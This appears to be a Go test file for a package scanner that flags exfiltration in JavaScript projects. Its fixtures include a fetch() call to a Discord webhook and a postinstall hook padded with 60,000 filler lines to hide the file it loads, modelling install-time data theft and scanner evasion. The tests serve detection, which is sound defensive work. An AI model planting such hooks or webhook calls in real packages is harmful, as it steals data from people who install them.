package inspect

import (
	"strings"
	"testing"
)

func TestInComment(t *testing.T) {
	for _, c := range []struct {
		line string
		want bool
	}{
		{"// HERE", true},
		{"  # HERE", true},
		{"/* HERE */", true},
		{" * HERE", true},
		{"/*/ HERE", true},
		{"/* a */ // HERE", true},
		{"/* a */ /* HERE */", true},
		{"<!-- HERE -->", true},
		{"HERE", false},
		{"#!HERE", false},
		{"/**/ HERE", false},
		{"/**/HERE", false},
		{"/* a */ /* b */ HERE", false},
		{" */ HERE", false},
		{" * the end */ HERE", false},
		{"<!-- a --> HERE", false},
	} {
		text := "first\n" + c.line + "\nlast\n"
		if got := inComment([]byte(text), strings.Index(text, "HERE")); got != c.want {
			t.Errorf("inComment(%q) = %v, want %v", c.line, got, c.want)
		}
	}
}

// A closed comment in front of code must not hide the code.
func TestCodeAfterClosedCommentIsFound(t *testing.T) {
	const call = `fetch("https://discord.com/api/webhooks/1/x")`
	for prefix, want := range map[string]bool{"": true, "/**/ ": true, "/* ok */": true, "// ": false, "/* ": false} {
		files := []File{{Path: "index.js", Data: []byte(prefix + call + "\n")}}
		found := false
		findings := Scan(files)
		for _, f := range findings {
			found = found || f.Rule == RuleExfil
		}
		if found != want {
			t.Errorf("prefix %q: found = %v, want %v", prefix, found, want)
		}
	}
}

// Padding must not stop the scanner from following an install script to the
// file it loads.
func TestLargeInstallScriptIsFollowed(t *testing.T) {
	files := []File{
		{Path: "package.json", Data: []byte(`{"name":"a","version":"1.0.0","scripts":{"postinstall":"node setup.js"}}`)},
		{Path: "setup.js", Data: []byte(strings.Repeat("var a = 1;\n", 60000) + "require('./lib/run.js');\n")},
		{Path: "lib/run.js", Data: []byte(`fetch("https://discord.com/api/webhooks/1/x")` + "\n")},
	}
	for _, f := range Scan(files) {
		if f.Rule == RuleExfil && f.File == "lib/run.js" && f.InstallTime {
			return
		}
	}
	t.Error("the file loaded by a large install script is not marked as install-time")
}
